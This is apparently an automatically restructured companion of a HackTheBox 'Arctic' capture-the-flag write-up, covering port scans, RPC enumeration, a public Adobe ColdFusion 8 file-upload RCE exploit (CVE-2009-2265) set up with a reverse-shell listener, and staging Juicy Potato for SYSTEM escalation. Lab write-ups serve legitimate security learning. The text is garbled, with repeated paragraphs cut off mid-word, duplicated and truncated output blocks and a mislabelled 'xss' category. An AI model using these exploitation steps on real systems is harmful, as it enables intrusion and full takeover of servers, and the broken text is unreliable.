# Arctic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-86000482DA5AF9EA`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Arctic/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Arctic/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Arctic machine, you'll learn: Exploiting Adobe ColdFusion 8 Remote Code Execution (RCE) via file upload vulnerability, privilege escalation via abusing SeImpersonatePrivilege with Juicy Potato, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Arctic machine, you'll learn: Exploiting Adobe ColdFusion 8 Remote Code Execution (RCE) via file upload vulnerability, privilege escalation via abusing SeImpersonatePrivilege with Juicy Potato, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Arctic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- RPC on TCP port 135
- Unknown service on TCP port 8500
- Unknown service on TCP port 8500 (command 2)

## Tools

nmap, curl, netcat, python, file, radare2, impacket

## Phases

### enumeration: Service Enumeration

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 3 port are opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|13:47:16(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|13:47:19(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|13:47:23(HKT)]
└> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -Pn -oN scanning/rustscan.txt
[...]
Open {target_ip}:135
Open {target_ip}:8500
Open {target_ip}:49154
[...]
PORT      STATE SERVICE REASON  VERSION
135/tcp   open  msrpc   syn-ack Microsoft Windows RPC
8500/tcp  open  fmtp?   syn-ack
49154/tcp open  msrpc   syn-ack Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|13:47:43(HKT)]
└> sudo nmap -sU -Pn $RHOSTS -oN scanning/nmap-udp-top1000.txt
[...]
Not shown: 1000 open|filtered udp ports (no-response)

### analysis: RPC on TCP port 135

Note: Microsoft Remote Procedure Call (RPC), also known as a function call or a subroutine call, is a protocol that uses the client-server model in order to allow one program to request service from a program on another computer without having to understand the details of that computer's network. MSRPC was originally derived from open source software but has been developed further and copyrighted by Microsoft. (From https://book.hacktricks.xyz/network-services-pentesting/135-pentesting-msrpc) In

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|13:58:21(HKT)]
└> impacket-rpcdump $RHOSTS -p 135 | tee rpcdump.txt
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Retrieving endpoint list from {target_ip}
Protocol: [MS-RSP]: Remote Shutdown Protocol 
Provider: wininit.exe 
UUID    : D95AFE70-A6D5-4259-822E-2C84DA1DDB0D v1.0 
Bindings: 
          ncacn_ip_tcp:{target_ip}[49152]
          ncalrpc:[WindowsShutdown]
          ncacn_np:\\ARCTIC[\PIPE\InitShutdown]
          ncalrpc:[WMsgKRpc0839F0]

Protocol: N/A 
Provider: winlogon.exe 
UUID    : 76F226C3-EC14-4325-8A99-6A46348418AF v1.0 
Bindings: 
          ncalrpc:[WindowsShutdown]
          ncacn_np:\\ARCTIC[\PIPE\InitShutdown]
          ncalrpc:[WMsgKRpc0839F0]
          ncalrpc:[WMsgKRpc086FB1]
[...]
Protocol: [MS-CMPO]: MSDTC Connection Manager: 
Provider: msdtcprx.dll 
UUID    : 906B0CE0-C70B-1067-B317-00DD010662DA v1.0 
Bindings: 
          ncalrpc:[LRPC-c3625abe31a51a7ce3]
          ncalrpc:[OLE07D71D1BD1

### analysis: Unknown service on TCP port 8500

Hmm? TCP port 8500 is a web server, and the webroot directory has 2 directories: CFIDE/ and cfdocs/. CFIDE/: cfdocs/: After Googling "what is TCP port 8500", "CFIDE", "cfdocs", and reading file cfdocs/dochome.htm, it's clear that this TCP port 8500 is a *Adobe ColdFusion*: Note: Adobe ColdFusion is a commercial rapid web-application development computing platform written in Java. ColdFusion was originally designed to make it easier to connect simple HTML pages to a database. (From https://en.wik

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:05:57(HKT)]
└> curl -s http://$RHOSTS:8500/ | html2text
****** Index of / ******

===============================================================================
CFIDE/               dir   03/22/17 08:52 Î¼Î¼
cfdocs/              dir   03/22/17 08:55 Î¼Î¼
===============================================================================
```

### analysis: Unknown service on TCP port 8500 (command 2)

Hmm? TCP port 8500 is a web server, and the webroot directory has 2 directories: CFIDE/ and cfdocs/. CFIDE/: cfdocs/: After Googling "what is TCP port 8500", "CFIDE", "cfdocs", and reading file cfdocs/dochome.htm, it's clear that this TCP port 8500 is a *Adobe ColdFusion*: Note: Adobe ColdFusion is a commercial rapid web-application development computing platform written in Java. ColdFusion was originally designed to make it easier to connect simple HTML pages to a database. (From https://en.wik

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:08:33(HKT)]
└> curl -s http://$RHOSTS:8500/CFIDE/ | html2text
****** Index of /CFIDE/ ******

===============================================================================
Parent_..                                              dir   03/22/17 08:52
Î¼Î¼
Application.cfm                                       1151   03/18/08 11:06
ÏÎ¼
adminapi/                                              dir   03/22/17 08:53
Î¼Î¼
administrator/                                         dir   03/22/17 08:55
Î¼Î¼
classes/                                               dir   03/22/17 08:52
Î¼Î¼
componentutils/                                        dir   03/22/17 08:52
Î¼Î¼
debug/                                                 dir   03/22/17 08:52
Î¼Î¼
images/                                                dir   03/22/17 08:52
Î¼Î¼
install.cfm                                          12077   03/18/08 11:06
ÏÎ¼
multiservermonitor-access-policy.xml                   278   03/18/08 11:07
ÏÎ¼
probe.cfm                                            30778   03/18/08 11:06
ÏÎ¼
scripts/                                               dir   03/22/17 08:52
Î¼Î¼
wizards/                                               dir   03/22/17 08:52
Î¼Î¼
===============================================================================
```

### analysis: Unknown service on TCP port 8500 (command 3)

Hmm? TCP port 8500 is a web server, and the webroot directory has 2 directories: CFIDE/ and cfdocs/. CFIDE/: cfdocs/: After Googling "what is TCP port 8500", "CFIDE", "cfdocs", and reading file cfdocs/dochome.htm, it's clear that this TCP port 8500 is a *Adobe ColdFusion*: Note: Adobe ColdFusion is a commercial rapid web-application development computing platform written in Java. ColdFusion was originally designed to make it easier to connect simple HTML pages to a database. (From https://en.wik

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:09:04(HKT)]
└> curl -s http://$RHOSTS:8500/cfdocs/ | html2text
****** Index of /cfdocs/ ******

===============================================================================
Parent_..                           dir   03/22/17 08:55 Î¼Î¼
copyright.htm                      3026   03/22/17 08:55 Î¼Î¼
dochome.htm                        2180   03/22/17 08:55 Î¼Î¼
getting_started/                    dir   03/22/17 08:55 Î¼Î¼
htmldocs/                           dir   03/22/17 08:55 Î¼Î¼
images/                             dir   03/22/17 08:55 Î¼Î¼
newton.js                          2028   03/22/17 08:55 Î¼Î¼
newton_ie.css                      3360   03/22/17 08:55 Î¼Î¼
newton_ns.css                      4281   03/22/17 08:55 Î¼Î¼
toc.css                             244   03/22/17 08:55 Î¼Î¼
===============================================================================
```

### exploitation: Initial Foothold

Armed with above information, we can search for public exploits via the offline version of Exploit-DB, searchsploit: In here, we can see there's a Remote Code/Command Execution (RCE) exploit in Adobe ColdFusion 8, let's mirror it: After reading through all the exploit code, this exploit Python script will exploit a file upload vulnerability in /CFIDE/scripts/ajax/FCKeditor/editor/filemanager/connectors/cfm/upload.cfm, and uses null byte (%00) to bypass the extension filter: The flow of the explo

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:16:33(HKT)]
└> searchsploit -m 50057
  Exploit: Adobe ColdFusion 8 - Remote Command Execution (RCE)
      URL: https://www.exploit-db.com/exploits/50057
     Path: /usr/share/exploitdb/exploits/cfm/webapps/50057.py
    Codes: CVE-2009-2265
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/siunam/ctf/htb/Machines/Arctic/50057.py
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:15:12(HKT)]
└> searchsploit adobe coldfusion 8
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
Adobe ColdFusion - 'probe.cfm' Cross-Site Scripting                  | cfm/webapps/36067.txt
Adobe ColdFusion - Directory Traversal                               | multiple/remote/14641.py
Adobe ColdFusion - Directory Traversal (Metasploit)                  | multiple/remote/16985.rb
Adobe ColdFusion 11 - LDAP Java Object Deserialization Remode Code E | windows/remote/50781.txt
Adobe Coldfusion 11.0.03.292866 - BlazeDS Java Object Deserializatio | windows/remote/43993.py
Adobe ColdFusion 2018 - Arbitrary File Upload                        | multiple/webapps/45979.txt
Adobe ColdFusion 6/7 - User_Agent
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:23:41(HKT)]
└> python3 50057.py 

Generating a payload...
Payload size: 1495 bytes
Saved as: a8b0f6c3f98a496f816e77c8c98d81f2.jsp

Pri

### exploitation: Initial Foothold (command 2)

Armed with above information, we can search for public exploits via the offline version of Exploit-DB, searchsploit: In here, we can see there's a Remote Code/Command Execution (RCE) exploit in Adobe ColdFusion 8, let's mirror it: After reading through all the exploit code, this exploit Python script will exploit a file upload vulnerability in /CFIDE/scripts/ajax/FCKeditor/editor/filemanager/connectors/cfm/upload.cfm, and uses null byte (%00) to bypass the extension filter: The flow of the explo

```python
if __name__ == '__main__':
    # Define some information
    lhost = '{target_ip}'
    lport = 443
    rhost = "{target_ip}"
    rport = 8500
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:15:12(HKT)]
└> searchsploit adobe coldfusion 8
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
Adobe ColdFusion - 'probe.cfm' Cross-Site Scripting                  | cfm/webapps/36067.txt
Adobe ColdFusion - Directory Traversal                               | multiple/remote/14641.py
Adobe ColdFusion - Directory Traversal (Metasploit)                  | multiple/remote/16985.rb
Adobe ColdFusion 11 - LDAP Java Object Deserialization Remode Code E | windows/remote/50781.txt
Adobe Coldfusion 11.0.03.292866 - BlazeDS Java Object Deserializatio | windows/remote/43993.py
Adobe ColdFusion 2018 - Arbitrary File Upload                        | multiple/webapps/45979.txt
Adobe ColdFusion 6/7 - User_Agent
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:23:41(HKT)]
└> python3 50057.py 

Generating a payload...
Payload size: 1495 bytes
Saved as: a8b0f6c3f98a496f816e77c8c98d81f2.jsp

Pri

### analysis: arctic\\tolis to NT AUTHORITY\\SYSTEM

After gaining initial foothold on the target machine, we can perform system enumerations to escalate our privilege. Local users: Non-default user: tolis User tolis details: Nothing useful, as tolis is only a member of local group Users. System information: Windows version: Windows Server 2008 Build 7600 Maybe we can exploit some Kernel Exploits (KE)? User tolis's privilege: User tolis' has SeImpersonatePrivilege. Maybe we can use potato exploit to escalate our privilege to SYSTEM? Unquoted servi

```bash
C:\ColdFusion8\runtime\bin>wmic service get name,displayname,pathname,startmode |findstr /i "Auto" |findstr /i /v "C:\Windows\\" |findstr /i /v """
ColdFusion 8 .NET Service                               ColdFusion 8 .NET Service        C:\ColdFusion8\jnbridge\CF8DotNetsvc.exe                                                                        Auto
```

**Expected:** C:\ColdFusion8\runtime\bin>net user
[...]
-------------------------------------------------------------------------------
Administrator            Guest                    tolis                    
[...]
...
C:\ColdFusion8\runtime\bin>net user tolis
User name                    tolis
Full Name                    tolis
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
C:\ColdFusion8\runtime\bin>systeminfo
[...]
OS Name:                   Microsoft Windows Server 2008 R2 Standard 
OS Version:                6.1.7600 N/A Build 7600
[...]
System Type:               x64-based PC
[...]
...
C:\ColdFusion8\runtime\bin>whoami /priv
[...]
Privilege Name                Description                               State   
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
...
C:\ColdFusion8\runtime\bin

### analysis: arctic\\tolis to NT AUTHORITY\\SYSTEM (command 2)

After gaining initial foothold on the target machine, we can perform system enumerations to escalate our privilege. Local users: Non-default user: tolis User tolis details: Nothing useful, as tolis is only a member of local group Users. System information: Windows version: Windows Server 2008 Build 7600 Maybe we can exploit some Kernel Exploits (KE)? User tolis's privilege: User tolis' has SeImpersonatePrivilege. Maybe we can use potato exploit to escalate our privilege to SYSTEM? Unquoted servi

```bash
C:\ColdFusion8\runtime\bin>icacls C:\ColdFusion8\jnbridge\CF8DotNetsvc.exe
C:\ColdFusion8\jnbridge\CF8DotNetsvc.exe ARCTIC\tolis:(I)(F)
                                         NT AUTHORITY\SYSTEM:(I)(F)
                                         BUILTIN\Administrators:(I)(F)
                                         BUILTIN\Users:(I)(RX)
```

**Expected:** C:\ColdFusion8\runtime\bin>net user
[...]
-------------------------------------------------------------------------------
Administrator            Guest                    tolis                    
[...]
...
C:\ColdFusion8\runtime\bin>net user tolis
User name                    tolis
Full Name                    tolis
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
C:\ColdFusion8\runtime\bin>systeminfo
[...]
OS Name:                   Microsoft Windows Server 2008 R2 Standard 
OS Version:                6.1.7600 N/A Build 7600
[...]
System Type:               x64-based PC
[...]
...
C:\ColdFusion8\runtime\bin>whoami /priv
[...]
Privilege Name                Description                               State   
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
...
C:\ColdFusion8\runtime\bin

### analysis: arctic\\tolis to NT AUTHORITY\\SYSTEM (command 3)

After gaining initial foothold on the target machine, we can perform system enumerations to escalate our privilege. Local users: Non-default user: tolis User tolis details: Nothing useful, as tolis is only a member of local group Users. System information: Windows version: Windows Server 2008 Build 7600 Maybe we can exploit some Kernel Exploits (KE)? User tolis's privilege: User tolis' has SeImpersonatePrivilege. Maybe we can use potato exploit to escalate our privilege to SYSTEM? Unquoted servi

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:52:15(HKT)]
└> file /opt/juicy-potato/JuicyPotato.exe
/opt/juicy-potato/JuicyPotato.exe: PE32+ executable (console) x86-64, for MS Windows, 7 sections
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Arctic)-[2023.08.02|14:52:19(HKT)]
└> python3 -m http.server -d /opt/juicy-potato/ 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** C:\ColdFusion8\runtime\bin>net user
[...]
-------------------------------------------------------------------------------
Administrator            Guest                    tolis                    
[...]
...
C:\ColdFusion8\runtime\bin>net user tolis
User name                    tolis
Full Name                    tolis
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
C:\ColdFusion8\runtime\bin>systeminfo
[...]
OS Name:                   Microsoft Windows Server 2008 R2 Standard 
OS Version:                6.1.7600 N/A Build 7600
[...]
System Type:               x64-based PC
[...]
...
C:\ColdFusion8\runtime\bin>whoami /priv
[...]
Privilege Name                Description                               State   
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
...
C:\ColdFusion8\runtime\bin

### analysis: Rooted

root.txt:

**Expected:** C:\Users\Administrator\Desktop>type root.txt
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Arctic/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Arctic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
